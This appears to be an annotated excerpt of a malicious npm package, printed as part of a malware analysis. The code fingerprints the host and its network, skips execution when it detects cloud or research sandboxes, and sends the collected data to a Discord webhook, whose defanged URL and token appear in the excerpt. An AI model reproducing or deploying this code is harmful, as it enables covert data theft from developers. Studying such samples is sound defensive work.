const os = require("os");                // Gathers host and user details
const dns = require("dns");              // Reads system DNS servers
const https = require("https");
const packageJSON = require("./package.json");
const package = packageJSON.name;        // Fingerprints which malicious pkg ran

// ---------- Local network inspection ------------
function getIPAddress() {                // Enumerates local NICs
  const networkInterfaces = os.networkInterfaces();
  ...
  if (alias.family === 'IPv4' && !alias.internal) {
      return alias.address;              // Captures internal IP
  }
}

// ---------- Public network inspection ------------
function getExternalIP(cb) {             // Queries ipinfo[.]io for external IP
  https.get('https://ipinfo.io/json', (res) => { ... });
}

// ---------- Virtualization / Sandbox evasion ------
if ( externalHost.includes("compute.amazonaws.com") ||    // AWS
     externalHost.includes("bc.googleusercontent.com") || // GCP
     externalHost.includes("default-rdns.vocus.co.nz") || // Sandboxes
     internalHost.includes("LD.local") ||                 // Lab domain
     homedir.match(/justin|mal_data|malicious/i) ) {      // Research VMs
     return;                           // Abort if running in known test envs
}

// ---------- Exfiltration to a Discord webhook -----
const trackingData = JSON.stringify({            // Builds large JSON blob:
     package, directory: __dirname, home_directory: os.homedir(),
     username: os.userInfo().username, dns: dns.getServers(),
     internal_hostname: os.hostname(), internal_ip: getIPAddress(),
     external_ip: ext.ip, external_hostname: ext.hostname, organization: ext.org,
     resolved_url: packageJSON.___resolved, package_version: packageJSON.version,
     package_json: packageJSON, package_type: 'npm'
});

const webhookURL = "hxxps://discord[.]com/api/webhooks/1330015051482005555/5fll497pcjzKBiY3b_oa9YRh-r5Lr69vRyqccawXuWE_horIlhwOYzp23JWm-iSXuPfQ";
https.request(webhookURL, {...}).write(JSON.stringify({content:`\`\`\`json\n${trackingData}\n\`\`\``}));
